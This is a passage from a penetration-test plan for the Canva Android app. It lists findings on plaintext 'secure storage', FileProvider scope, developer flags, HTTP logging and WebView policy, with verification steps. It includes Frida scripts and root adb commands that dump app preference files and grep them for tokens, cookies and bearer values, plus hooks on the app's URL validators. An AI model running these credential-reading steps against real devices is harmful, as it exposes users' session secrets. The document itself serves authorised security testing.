The contrast (accepted vs. denied) is the proof shape for "missing permission protection".

**Evidence required:** both `am broadcast` outputs, logcat with the AppsFlyer line, the prefs value before/
after, and a network capture of the resulting AppsFlyer event if the app is online.

**Severity note:** this is a **vendor-SDK** finding. Canva cannot fix it without dropping/updating AppsFlyer;
report it as a low/medium business-integrity issue, not user-data exposure.

---

### F-05 — "SecureStorage" is plaintext `SharedPreferences` (with `isSecureStorageAvailable()` hard-coded true)

**Status:** CONFIRMED-STATIC (contents are the open question)
**Code:**
- `defpackage/rv6.java` (`SecureStorageServiceImpl.kt`) — implements
  `SecureStorageHostServiceClientProto$SecureStorageService`:
  - `getItem` → `((SharedPreferences) this.l.getValue()).getString(key, null)` — `rv6.java:79`
  - `setItem` → `edit().putString(key, value).commit()` — `rv6.java:241`
  - `removeItem` → `edit().remove(key).commit()` — `rv6.java:157`
  - `isSecureStorageAvailable()` → `new SecureStorageProto$IsSecureStorageAvailableResponse.invoke(true)`
    — `rv6.java:293`
- `defpackage/tk4.java:33` — the prefs file name: `getSharedPreferences("com.canva.crossplatform.secure_storage", 0)`.
- Smali correlation: `smali_extract/tk4.smali:167` (`const-string "com.canva.crossplatform.secure_storage"`),
  `smali_extract/rv6.smali` (same three methods, `SharedPreferences;->getString`/`edit()` chains).

**Impact.** The web layer (`https://www.canva.com` screens running in the app's WebView) can ask the native
side to persist a value it believes is "secure storage"; it lands in
`/data/data/com.canva.editor/shared_prefs/com.canva.crossplatform.secure_storage.xml` in cleartext.
`isSecureStorageAvailable()` always returns `true`, so the JS side never falls back to anything else.
Exploitability on a stock device is limited (`MODE_PRIVATE`, `allowBackup=false`, non-debuggable): an
attacker needs root, a forensic image, or a full-device backup that ignores `allowBackup`. **Severity
depends entirely on what the JS writes there** — if session tokens/OAuth secrets appear, this becomes a
medium finding (credential-at-rest in plaintext); if it only holds non-secret UI preferences, it is
informational.

**Dynamic procedure**

```bash
# 1. Baseline: prove the file is NOT shell-readable on a stock build (expected failure = good)
adb shell run-as com.canva.editor ls /data/data/com.canva.editor/shared_prefs
# -> expect: "run-as: package not debuggable" / SecurityException

# 2. Rooted lab device: dump before/after login
adb shell "su -c 'cat /data/data/com.canva.editor/shared_prefs/com.canva.crossplatform.secure_storage.xml'"
# (run with no session) -> note contents/size
# log in, exercise settings/security screens, then dump again
adb shell "su -c 'cat /data/data/com.canva.editor/shared_prefs/com.canva.crossplatform.secure_storage.xml'"

# 3. No root: read through the app itself with Frida
```
```javascript
// frida-prefs.js — read any shared_prefs file through the app's own uid
Java.perform(function () {
  var ctx = Java.use('android.app.ActivityThread').currentApplication().getApplicationContext();
  var File = Java.use('java.io.File');
  var FIS = Java.use('java.io.FileInputStream');
  var dir = File.$new(ctx.getApplicationInfo().dataDir.value + '/shared_prefs');
  var names = dir.list();
  for (var i = 0; i < names.length; i++) {
    var p = dir.getAbsolutePath() + '/' + names[i];
    try {
      var fis = FIS.$new(p);
      var buf = Java.array('byte', new Array(65536).fill(0));
      var n = fis.read(buf);
      var out = '';
      for (var j = 0; j < n && j < buf.length; j++) out += String.fromCharCode((buf[j] + 256) % 256);
      console.log('=== ' + names[i] + ' (' + n + ' bytes)\n' + out);
    } catch (e) { console.log('ERR ' + names[i] + ': ' + e); }
  }
});
```
```bash
frida -U -f com.canva.editor -l frida-prefs.js --no-pause | tee evidence/F-05-prefs.txt
grep -iE "token|cookie|auth|session|jwt|eyJ|bearer|secret" evidence/F-05-prefs.txt
```
**Evidence required:** the prefs dump before/after login, the exact grep hits (or their absence), the failed
`run-as` output, and a `stat` of the file showing mode `660`/owner `u0_aXXX` (not world-readable).

**False-positive guard:** do not claim "tokens stored in plaintext" without a concrete value captured in the
dump. Absent a token, report only "API name/implementation mismatch (`isSecureStorageAvailable` always
true, no encryption)".

---

### F-06 — `FileProvider` exposes all of shared storage (`external-path path="."`) with URI grants enabled

**Status:** CONFIRMED-STATIC (configuration); no live grant path found in the base dex
**Code:** manifest line 119 —
`<provider android:name="androidx.core.content.FileProvider" android:authorities="@string/file_provider_authority" android:exported="false" android:grantUriPermissions="true">`;
`res/values/strings.xml:261` → `com.canva.editor.fileprovider`;
`res/xml/file_provider_paths.xml`:
```xml
<paths>
    <cache-path name="shared" path="shared/" />
    <cache-path name="blobstore" path="blobstore/" />
    <external-path name="external_files" path="." />
</paths>
```
**Impact.** If any code path calls `FileProvider.getUriForFile()` for an `external-path` URI and then grants
read/write via `FLAG_GRANT_*_URI_PERMISSION` (e.g. sharing an "export" or a media file), the receiving app
gets access to **any** file under `/storage/emulated/0` that the Canva uid can read — including other apps'
exports, Downloads, and documents — not just Canva's own files. The provider itself is not exported, so
there is no direct unauthorised read.

**Static caveat / false-positive guard:** `grep -rn "getUriForFile\|FLAG_GRANT_READ_URI_PERMISSION"
95f48fee76c9c5eee7b5396679d8b405-java/ smali_extract/` returns **zero** hits in this base split. Either the
share flows live in a split/native module, or the provider is stale dead config. Treat as **hardening**
unless a share flow is found.

**Dynamic procedure**

```bash
# 1. Confirm the provider is not directly reachable
adb shell content query --uri content://com.canva.editor.fileprovider/external_files/Download/
# -> expect: SecurityException / "Permission Denial" (not exported)

# 2. Find live grants: start a share/export flow, then look for granted URIs
adb shell dumpsys activity provider com.canva.editor.fileprovider
adb shell dumpsys package com.canva.editor | grep -i urigrant
```
Expected: step 1 denied; step 2 shows grants only while a share sheet is open, and each granted path should
be inside `shared/`, `blobstore/` or a Canva-owned external dir. If a grant for
`/storage/emulated/0/Download/...` (or any non-Canva path) appears, escalate and capture the grant +
`ls -l` of the target file.

**Evidence required:** both command outputs verbatim, plus the share-flow screenshot identifying which file
was shared.

---

### F-07 — Developer flags that switch off security controls (defaults verified in smali)

**Status:** SUSPECTED — the flags exist, defaults are safe, but they are the highest-value target on a
debug/dev device and are reachable through the in-app developer menu and the `remoteFlags` prefs file.

**Code / smali ground truth** (`defpackage/qd2*.smali`, `source "DeveloperFlagDefinition.kt"`):

| Flag | Smali file | Default (clinit) | Effect if true |
|---|---|---|---|
| `ForceAllowWebViewDebugging` | `smali_extract/qd2$l.smali` | `Boolean.FALSE` | `WebView.setWebContentsDebuggingEnabled(true)` (`defpackage/hm2.java:55`, gate at `smali_extract/fm2.smali:1532-1589`) |
| `enable-all-domains` | `smali_extract/qd2$e.smali` | `Boolean.FALSE` | Skips the in-WebView navigation allowlist (`defpackage/d95.java:67-97` method `d()`: `if (!this.b.d(qd2.e.h)) { ...origin checks... }`) → **any** origin loads inside the bridged WebView |
| `DisableHostnameValidation` | `smali_extract/qd2$d.smali` | `Boolean.FALSE` | `defpackage/ut3.java:32-34` returns `true` for *any* host → deep-link/auth-transfer host validation off |
| `HttpLogging` | `smali_extract/qd2$m.smali` | constructed with `true` (see F-08) | wires OkHttp `HttpLoggingInterceptor` (`defpackage/z81.java` → `defpackage/rv3.java`) |
| `LeakCanary` | `smali_extract/qd2$o.smali` | FALSE | memory analysis only |

**Impact if flipped.** `enable-all-domains` + the `Android` JS bridge (`defpackage/vf8.java:170`) is the
worst case: an attacker-supplied page would run inside a WebView that has the bridge and the user's
first-party cookies for canva.com is sent only to canva.com, but the bridge callbacks
(`onPageBuildIdentityReady(json)`, `editorShellLoaded()`, `getPageLocation()`) would be reachable from
attacker JS and any future bridge addition becomes remotely reachable. `DisableHostnameValidation` would let
`https://www.canva.com.evil.example/...` style hosts pass the login-transfer parsers. Because both are
device-local developer flags (default off, not remotely set in the base config), this is **not** a
production vulnerability today — but it is the correct place to test "is this build shipped with dev flags
enabled?" and to prove the control is real.

**Dynamic procedure**

```javascript
// frida-policy.js — prove the navigation policy and validator are live; log flag values
Java.perform(function () {
  try {
    var d95 = Java.use('d95');
    d95.d.implementation = function (req) {
      var url = (req === null) ? null : String(req.getUrl());
      var r = this.d(req);
      console.log('[policy] override=' + r + ' url=' + url);
      return r;
    };
    console.log('[frida] hooked d95.d (WebView navigation policy)');
  } catch (e) { console.log('[frida] d95 hook failed: ' + e); }
  try {
    var ut3 = Java.use('ut3');
    ut3.a.implementation = function (u) {
      var r = this.a(u);
      console.log('[hostvalidator] ' + (u === null ? null : u.toString()) + ' => ' + r);
      return r;
    };
    console.log('[frida] hooked ut3.a (deep-link host validator)');
  } catch (e) { console.log('[frida] ut3 hook failed: ' + e); }
  try {
    var WV = Java.use('android.webkit.WebView');
    WV.setWebContentsDebuggingEnabled.overload('boolean').implementation = function (v) {
      console.log('[webview-debug] setWebContentsDebuggingEnabled(' + v + ')');
      return WV.setWebContentsDebuggingEnabled(v);   // static call
    };
  } catch (e) { console.log('[frida] WV hook failed: ' + e); }
});
```
```bash
frida -U -f com.canva.editor -l frida-policy.js --no-pause | tee evidence/F-07-policy.txt
# drive the app to the login-transfer deep link and to a non-canva link inside the editor, then:
grep -E "\[policy\]|\[hostvalidator\]|\[webview-debug\]" evidence/F-07-policy.txt
# also dump the persisted dev-flag store (root/Frida)
adb shell "su -c 'cat /data/data/com.canva.editor/shared_prefs/remoteFlags.xml'" 2>/dev/null
```
Expected (safe build): `[webview-debug]` **absent**; `[policy] override=true` (blocked → external browser)
for `https://evil.example/...`; `[hostvalidator] ... => false` for a non-canva host; `remoteFlags.xml`
shows no `true` values for the three flags. Any deviation is a real finding: re-test with a hostile page and
capture the bridge calls.

**Evidence required:** the Frida log, the `remoteFlags.xml` dump, a screenshot showing whether the
non-canva URL opened inside the app or in an external browser, and (if the flag is true) `chrome://inspect`
attaching to the WebView.

---

### F-08 — `HttpLogging` flag is initialised `true`; logging interceptor may put headers/bodies in logcat

**Status:** SUSPECTED (initialisation seen in smali; runtime level and redaction unverified)
**Code:**
- `smali_extract/qd2$m.smali:35-56` — `new-instance qd2$m`, `const/4 v2, 0x1`,
  `const-string v1, "HttpLogging"`, `Lpd2;-><init>(String;Z...)`; `smali_extract/pd2.smali:29-45` shows the
  constructor's first slot is the `FALSE` default and the second the passed value (`Boolean.valueOf(p2)`), so
  the *current* value for this build is `true` while the reset default is `false`.
- `defpackage/z81.java:27-37` / `smali_extract/z81.smali` — when `lr2.d(qd2.m)` is true, an `rv3` (OkHttp
  `HttpLoggingInterceptor`) is added to the interceptor chain; `defpackage/rv3.java` logs
  `"--> GET <url>"`, headers and body sizes.
- Sensitive-header helper: `defpackage/ut8.java:145-152` (`isSensitiveHeader("Authorization"|"Cookie"|
  "Proxy-Authorization"|"Set-Cookie")`) — the presence of a redaction helper suggests headers may be masked;
  **verify**, do not assume either way.
**Impact.** The app builds `Cookie`/`Authorization`-bearing requests itself
(`defpackage/ux1.java` Cronet cookie interceptor, `defpackage/au0.java` OkHttp cookie jar,
`defpackage/co7.java:208` `Authorization: Bearer`). If these are logged at HEADERS/BODY level, session
material lands in logcat (`I/okhttp.HttpLoggingInterceptor`-style lines). Cross-app read is not possible on
modern Android without `READ_LOGS`; the realistic impact is via bug reports, crash logs, and USB-debugging
sessions. Note the app also ships Sentry (`io/sentry/**`) and Braze, which can forward log context.

**Dynamic procedure**

```bash
adb logcat -c
adb shell am force-stop com.canva.editor
adb logcat -v time | tee evidence/F-08-logcat.txt &
# log in / open editor / trigger an API call
grep -nE '"-->|<--|HttpLogging|okhttp' evidence/F-08-logcat.txt | head -50
grep -niE 'cookie|authorization|bearer|eyJ' evidence/F-08-logcat.txt | head -20
```
Expected: either no `-->` lines at all (flag effectively off → close F-08 as refuted) or log lines whose
header section shows `Cookie: ██` / `Authorization: ██` (redaction) or raw secrets (**real finding**, then
capture the raw line and the value's prefix only — redact before sharing).

**Evidence required:** the logcat excerpt, the correlated Burp request (to prove the logged value is the
live session cookie), and the flag value read via Frida/`remoteFlags.xml`. Redact secrets in the report.

---

### F-09 — WebView configuration: broad capabilities behind a strict origin gate

**Status:** CONFIRMED-STATIC (control present; residual risk documented)
**Code:** `defpackage/vf8.java:170-195` — every WebView created by `WebViewFactory` gets:
`addJavascriptInterface(new WebViewJavascriptInterface.JsInterface(), "Android")`,
`setJavaScriptEnabled(true)`, `setJavaScriptCanOpenWindowsAutomatically(true)`,
`setDatabaseEnabled(true)`, `setGeolocationEnabled(true)`, `setDomStorageEnabled(true)`,
`setMediaPlaybackRequiresUserGesture(false)`, `setSupportMultipleWindows`-adjacent flags, and
`CookieManager.setAcceptThirdPartyCookies(webView, true)`.
**Bridge surface** (`com/canva/crossplatform/common/plugin/WebViewJavascriptInterface.java:32-93`):
`detectedOfflineStatus()`, `editorShellLoaded()`, `getBackButtonEventName()`, `getPageLocation()`,
`onEditorSkeletonMounted()`, `onPageBuildIdentityReady(String json)`. All are annotated `@JavascriptInterface`;
all are state signals — none touch the filesystem, intents, or credentials. `onPageBuildIdentityReady`
deserialises attacker-shaped JSON into `zp5` and, on success, stores it in `aq5` (a state holder that gates
preload/`WebViewJavascriptInterface.b()`), i.e. it can influence app navigation state, not execute anything.
- `defpackage/d95.java:67-97` method `d()`): loads inside the WebView
scheme+host+port match the app origin, or the URL is `file://…`/`about:blank`, or it matches the regex
allowlist — and the allowlist is **empty** (`defpackage/ip2.java`, an empty immutable `Set`), i.e. effectively
"canva.com only". Everything else is logged and handed to the system browser
(`i38.f(...)`, message `"Navigation blocked, attempting to open in external browser: "`).
Smali correlation: `smali_extract/d95.smali:258-...` (same method, same constants), `smali_extract/vf8.smali`
(settings/bridge), `smali_extract/ip2.smali` (empty set).
**Assessment.** This refutes the MobSF "Insecure WebView Implementation" warning *for the default config*:
JS is enabled, but content is same-origin-gated and the bridge is narrow. Residual risks to test:
1. A canva.com XSS becomes bridge-reachable (expected; XSS is out of scope here);
2. `file://` is on the *allow* side of the policy, and `setAllowFileAccess`/`setAllowContentAccess` are never
   called — on targetSdk 36 the platform default is `false`, so the file origin should be dead;
3. the `enable-all-domains` flag (F-07) removes the gate entirely.

**Dynamic procedure**

```bash
# does a file:// URL load inside the app WebView?
adb shell am start -a android.intent.action.VIEW -d "file:///data/data/com.canva.editor/shared_prefs/remoteFlags.xml"
# expected: blocked / external browser / file-not-found — never rendered inside the editor WebView
# prove allowFileAccess state via Frida
frida -U -f com.canva.editor -l frida-policy.js --no-pause
#   then, in Frida REPL: Java.scheduleOnMainThread -> dump settings of the live WebView is app-specific;
#   simplest reliable check is the navigation result above.
# prove chrome://inspect is NOT available on a production install
#   (open chrome://inspect on the host while the app is running) -> expect no "com.canva.editor" target
```
**Evidence required:** screenshot of the non-canva/file URL outcome, absence in `chrome://inspect`,
`[policy]` log lines, and (if you can attach) the bridge call log.

---

### F-10 — REFUTED: "Remote WebView debugging is enabled" (MobSF HIGH)

`defpackage/hm2.java:55` calls `WebView.setWebContentsDebuggingEnabled(true)`, but the caller is gated:
`smali_extract/fm2.smali:1532-1589` checks `environment.d(qd2$l)` (**`ForceAllowWebViewDebugging`, default
`FALSE`** — `smali_extract/qd2$l.smali:35-42`) **and** `e16.a(context)` (main-process check,
`smali_extract/e16.smali` → `ProcessUtils`). With the flag off, the call never happens.
**Verification (do this in the report as a positive result):**
```bash
# production install, app running with a WebView open:
# host Chrome: chrome://inspect  -> no "com.canva.editor" WebView target listed
# and:
frida -U -f com.canva.editor -l frida-policy.js --no-pause | grep webview-debug   # expect no line
```

### F-11 — REFUTED: CBC/PKCS5 "padding oracle" (MobSF HIGH)

`defpackage/bk7.java` (`StringCipher`, from the LINE SDK, used for LINE OAuth token at-rest encryption)
uses `AES/CBC/PKCS5Padding` **inside an encrypt-then-MAC construction**:
- encrypt (`bk7.java:96-136`): `Cipher.init(1, aesKey, IvParameterSpec(random16))`, then `Mac(HmacSHA256)` over
  `iv||ciphertext`, digest appended (`bk7.java:105-113`);
- decrypt (`bk7.java:62-95`): HMAC verified with `MessageDigest.isEqual(...)` at line 71 **before**
  `Cipher.init(2, ...)` at line 72; failure throws `"Cipher text has been tampered with."`.
No oracle exists: a modified ciphertext is rejected by the MAC with a constant-time compare before any
padding is touched. Key derivation (`bk7.java:137-171`) is `PBKDF2WithHmacSHA1, 5000 iters` over
`Build.MODEL+MANUFACTURER+SERIAL+ANDROID_ID+packageName` with a random 16-byte salt in
`com.linecorp.linesdk.sharedpreference.encryptionsalt` (`bk7.java:141-165`) — device-bound, not
password-derived, but that is a design choice of the LINE SDK, not a padding oracle.

### F-12 — REFUTED (as a remote risk): cleartext traffic

`res/xml/network_security_config.xml` permits cleartext **only for `localhost`**
(`<domain includeSubdomains="false">localhost</domain>`). All `http://` literals in the four dex files are
`127.0.0.1`/`localhost` (OpenTelemetry OTLP exporter `http://localhost:4318/v1/traces`) or XML namespaces
(`http://ns.adobe.com/...`, `http://www.w3.org/...`). No app endpoint uses `http://`; there is no
`usesCleartextTraffic="true"`.
**Verification:** `unzip -p base_2_.apk classes*.dex | strings | grep -E '^http://'` (expect only the
loopback/namespace hits above), and a Burp/proxy run showing no plaintext HTTP to a remote host.

### F-13 — REFUTED: "uses SSL certificate pinning" (MobSF SECURE)

`defpackage/i51.java` is a copy of OkHttp's `CertificatePinner` and `defpackage/kk5.java:115,290` assigns the
**empty** pinner (`i51.c = new i51(emptySet, null)`); `defpackage/li1.java:452-467` only *reports* the leaf
pin when a hostname check fails. A repo-wide search for `sha256/` finds only the pin-formatting helper
(`i51$a`), no `add(host, "sha256/…")` call. **Consequence for testing:** no pinning bypass is needed; the
only obstacle is Android's user-CA restriction (targetSdk 36), solved by a system CA or the Frida trust
override in §2.3. Consequence for reporting: do **not** credit pinning as a control.

### F-14 — REFUTED: backup-based data extraction

`android:allowBackup="false"` (manifest line 112); `res/xml/backup_rules.xml` is an empty
`<full-backup-content/>`; `res/xml/appsflyer_data_extraction_rules.xml` additionally excludes the AppsFlyer
prefs/DB for cloud backup and device transfer.
**Verification:** `adb backup -f canva.ab com.canva.editor` → produces an empty/invalid backup (expect
`Backup ... 0 bytes` or `adb: unable to backup`), and `adb shell bmgr list transports` shows no eligible dataset. Also confirm the app
is not debuggable: `adb shell dumpsys package com.canva.editor | grep -i pkgFlags` → no `DEBUGGABLE`, and
`adb shell run-as com.canva.editor id` → `run-as: package not debuggable`.

### F-15 — Exported `KeepAliveService` (informational)

`org.chromium.customtabsclient.shared.KeepAliveService` (manifest line 327) is exported with no permission.
It is the AndroidX browser helper's empty `Service` (no `onBind` work beyond `null`), so the practical impact
is a no-op bind. Verify:
```bash
adb shell am startservice -n com.canva.editor/org.chromium.customtabsclient.shared.KeepAliveService
# expected: "Starting service ... " then no persistent component; dumpsys shows no bound clients
adb shell dumpsys activity services com.canva.editor | grep -A5 KeepAlive
```
Note in the report alongside F-04 as "SDK-inherited export" rather than a Canva-specific bug.

### F-16 — Task-affinity / `relinquishTaskIdentity` (expect refuted)

`SplashActivity` is `singleTask`, exported, `relinquishTaskIdentity="true"`; `Braze` sets a custom
`taskAffinity` on its (non-exported) trampoline activity. Classic StrandHogg-style task hijacking requires a
malicious app to set its own `taskAffinity` to `com.canva.editor` **and** the victim task to be resumable —
mitigated on API 28+ for the general case, but worth a 5-minute check on the test device:
```bash
adb shell dumpsys activity activities | grep -iE "taskAffinity|RealActivity|affinity"
# build a PoC app with <activity android:taskAffinity="com.canva.editor" android:excludeFromRecents="true">
# launch the Canva splash from the PoC and see whether the PoC activity is inserted into Canva's task
```
Expected: no insertion (Android refuses cross-app task reparenting). Record as "tested, not vulnerable" if so.

### F-17 — NOT-ASSESSABLE from this artefact

- **Canva Cast / BLE pairing keys** (`CastSetupProto$FetchPairingKey*`, `com/canva/admiral/ble/**`): only DTOs
  and thin native bridges are present; the pairing state machine runs in the web layer, so no static
  conclusion is possible. Test dynamically only if in scope.
- **Native code**: no `.so` in the base split (see scope note) — NVE/`io.castle`/libwebp-class parsing bugs
  cannot be assessed here.
- **Server-side authorization** (entitlements, team roles, share-link permissions): out of scope by nature;
  any client-side "premium gating" observation must be validated against the API in Burp before it is
  reported.

---

## 4. Correlated observations worth one paragraph each in the final report

1. **No plaintext session store found in Java.** Session material is carried as cookies through the WebView
   `CookieManager` and through `Cookie`-header interceptors (`ux1.java` Cronet, `au0.java` OkHttp), with a
   domain/path-matching cookie jar (`vm1.b(url)`); `X-Canva-Auth`/`X-Canva-Authz` appear in a
   header set (`ax3.java:29`) but no `getSharedPreferences(...token...)`/`putString("token"` sink exists in
   app code. This is a *negative* result that should be stated (it refutes the generic MobSF
   "insecure data storage" narrative) — with F-05 as the qualifier.
2. **Deep-link host validation is real** (`ut3.a`) and is applied by the login-transfer / join-team /
   external-URL parsers (`cs4.java`, `ds4.java`, `s74.java`, `lx2.java`), all reached only when the
   corresponding remote flag is on (`h03.p0`, `h03.q0`, `h03.u`). The parser set is: referrals, notification
   settings, external URL, login transfer start/finish, login switch, join team, Canva Cast, external
   payment v2 (`cx2.java` → `DeepLinkEvent.ForwardToBrowserFlow`).
3. **External payment v2** (`canvaeditor://external-payment-v2?...`) is forwarded to the browser flow
   (`cx2.java:11-17`, `p72.java` → `s5.e(...)`): it does **not** mark a purchase locally. Confirm in Burp
   that entitlement changes come from the server, i.e. no client-side "payment success" trust.
4. **OAuth callback surface is the CCT flow, not a token-in-URL handler.** The redirect URI is parsed by
   `b.java` and returned to the coordinator, which applies a per-flow URI predicate (`uu0.java:92-96`); the
   OAuth providers themselves check `state` where they implement it (LINE SDK
   `com/linecorp/linesdk/auth/internal/b.java:236`). F-01 is the place to attack this, not the parser.

---

## 5. Execution plan (in priority order)

| Step | Test | Time | Why first |
|---|---|---|---|
| 1 | F-07 flag enumeration + `remoteFlags.xml` dump + `[webview-debug]` check | 15 min | If `enable-all-domains`/`ForceAllowWebViewDebugging` is on in the shipped build, everything else is moot |
| 2 | F-10/F-13/F-12/F-14 negative controls | 20 min | Cheap, high-credibility "tested not vulnerable" rows; also fixes the MobSF noise in the report |
| 3 | F-05 prefs dump before/after login | 20 min | Determines whether "plaintext secure storage" is medium or informational |
| 4 | F-01 launch + forged result (PoC app) | 60 min | Highest remaining impact candidate; needs the PoC app anyway |
| 5 | F-04 broadcast accepted vs C2DM denied | 10 min | Clean, self-contained proof |
| 6 | F-02 deep-link matrix (A–E) | 45 min | Documents the auth-transfer CSRF ceiling honestly |
| 7 | F-03 Frida `launch_arguments` | 20 min | Proves the host is pinned to canva.com (or not) |
| 8 | F-06 provider/grant inspection | 20 min | Cheap hardening confirmation |
| 9 | F-16 task-affinity experiment | 20 min | Expected refuted; cheap to close |
| 10 | F-08 logcat HTTP logging | 20 min | Close as refuted or escalate |

---

## 6. Evidence checklist (what must exist before any finding is called CONFIRMED)

For every finding, the evidence pack must contain:
1. **Static anchor** — file + line (Java) and the matching smali file (already cited above). No claim
   without both.
2. **Dynamic proof** — either a logcat line, a `dumpsys` block, a Frida log, or a HTTP request/response pair
   from Burp, tied to a **unique marker** you injected (e.g. `HERMES-PATH`, `poc-0001`,
   `referrer=hermes_poc_<epoch>`) so the run cannot be confused with background traffic or a stale retry.
3. **Before/after** where state is involved (prefs dump, component state, account state).
4. **Negative control** for every "accepted/denied" claim (e.g. the C2DM broadcast denial next to the
   AppsFlyer acceptance).
5. **Session hygiene note** — device wiped or app data cleared between variants (`pm clear`), both apps
   force-stopped before each `am start` variant (otherwise the previous task is reused and you test the old
   screen).

Suggested layout (create only when you start testing; keep the original artefacts untouched):

```
evidence/
  F-01-launch.png  F-01-poc-result.png  F-01-logcat.txt  F-01-burp.xml
  F-02-A.txt ... F-02-E.txt  F-02-screens/
  F-03-frida.txt   F-03-burp.xml
  F-04-broadcast.txt  F-04-c2dm-negative.txt  F-04-prefs.txt
  F-05-prefs-before.txt  F-05-prefs-after.txt  F-05-runas.txt
  F-06-content-query.txt  F-06-grants.txt
  F-07-flags.txt  F-07-policy.txt  F-07-remoteFlags.xml
  F-08-logcat.txt
  F-10-chrome-inspect.png  F-12-http-strings.txt  F-14-adb-backup.txt
  EVIDENCE-INDEX.md   (finding -> files -> verdict)
```

---

## 7. OWASP mapping of the current (static) picture

**OWASP Mobile Top 10 (2024):** M1 Improper Credential Usage — *tested, no plaintext creds found in Java
(F-05 pending)*; M2 Inadequate Supply Chain Security — AppsFlyer/Braze/Sentry/LINE/Facebook SDKs present,
SDK-exports found (F-04, F-15); M3 Insecure Authentication/Authorization — deep links are host-validated
(§4.2), F-01 pending; M4 Insufficient Input/Output Validation — F-03 (parcelable), F-09 (bridge JSON);
M5 Insecure Communication — cleartext only loopback (F-12), no pinning (F-13); M6 Inadequate Privacy
Controls — trackers/AD_ID, out of scope; M7 Insufficient Binary Protections — R8, anti-VM/anti-debug, no
native libs in split; M8 Security Misconfiguration — F-06, F-07, F-08; M9 Insecure Data Storage — F-05,
backups off (F-14); M10 Insufficient Cryptography — F-11 refuted.

**OWASP Top 10 (2025):** A01 Broken Access Control — F-01/F-03 (component-level access control);
A02 Security Misconfiguration — F-06/F-07/F-08; A03 Supply Chain — SDK exports (F-04); A04 Cryptographic
Failures — F-11 refuted; A05 Injection — no provider/SQL surface in this split; A06 Insecure Design — trust
placed in a nested `Intent` (F-02) and in a `Parcelable` from an exported activity (F-03); A07
Authentication Failures — pending F-01 step 2; A08 Software/Data Integrity — no pinning, repackaging
tolerance unknown (Castle); A09 Logging Failures — F-08; A10 SSRF — not applicable client-side.

---

## 8. Open questions to close during the dynamic pass

1. Does a fresh (non-cached) `BrowserFlowFinishResult.DataReceived` pass through the caller's URI predicate,
   or only cached replays (`uu0.java:92-96`)? → decides F-01's severity.
2. What does the JS layer actually put into `com.canva.crossplatform.secure_storage`? → decides F-05.
3. Is `HttpLogging` true at runtime in the shipped build, and does the interceptor redact `Cookie` /
   `Authorization`? → F-08.
4. Are the three security-relevant developer flags reachable from a non-debug UI, and are they persisted in
   `remoteFlags.xml` on a store install? → F-07 (and whether to report a "dev-menu reachable" issue).
5. Do any share/export flows actually call `FileProvider.getUriForFile` on an `external-path` URI? → F-06.
6. Does the shipped config enable the login-transfer deep-link flags (`h03.p0`, `h03.q0`) for all users? →
   decides whether F-02's login-transfer path is reachable at all (test with the real deep links, not the
   flag names in this report).
